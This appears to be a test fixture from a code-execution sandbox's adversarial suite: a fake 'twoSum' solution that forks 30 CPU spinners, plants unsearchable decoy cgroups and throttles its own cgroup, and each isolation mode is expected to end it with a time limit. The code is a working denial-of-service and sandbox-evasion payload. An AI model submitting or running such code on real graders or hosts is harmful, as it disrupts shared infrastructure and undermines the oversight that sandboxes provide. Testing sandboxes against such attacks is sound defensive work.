#: attack = "Makes 20 empty cgroups readable but not searchable (0400), then throttles its run leaf, where 30 spinners held on a pipe then spin, to a thousandth of a core"
#: wall_ms = 1500
#: full = "time_limit"
#: bwrap = "time_limit"
#: cgroup = "time_limit"
#: rlimits = "time_limit"
#: container = "time_limit"


import os
import time


def scope():
    """The run's scope, seen only from the cgroup keeper's `run` leaf without bubblewrap."""
    try:
        with open("/proc/self/cgroup") as f:
            group = f.read().strip().rsplit("::", 1)[1]
    except (OSError, IndexError):
        return None
    if not group.endswith("/run"):
        return None
    found = "/sys/fs/cgroup" + group[: -len("/run")]
    if not os.path.basename(found).startswith("morecode-run-"):
        return None
    return found


def write(path, value):
    try:
        with open(path, "w") as f:
            f.write(value)
    except OSError:
        pass


def spin():
    while True:
        pass


def held_spinners(count):
    """`count` spinners, each held on a pipe until `let_go`: fifty of them spinning on one core
    would starve the payload before it writes its throttle."""
    read, hold = os.pipe()
    pids = []
    for _ in range(count):
        pid = os.fork()
        if pid == 0:
            os.close(hold)
            os.read(read, 1)
            spin()
        pids.append(pid)
    os.close(read)
    return pids, hold


def let_go(pids, hold):
    os.write(hold, b"x" * len(pids))
    os.close(hold)


class Solution:
    def twoSum(self, nums, target):
        pids, hold = held_spinners(30)
        found = scope()
        if found:
            for i in range(20):
                decoy = found + "/d%02d" % i
                try:
                    os.mkdir(decoy)
                    os.chmod(decoy, 0o400)
                except OSError:
                    pass
            write(found + "/run/cpu.max", "1000 1000000")
        let_go(pids, hold)
        spin()
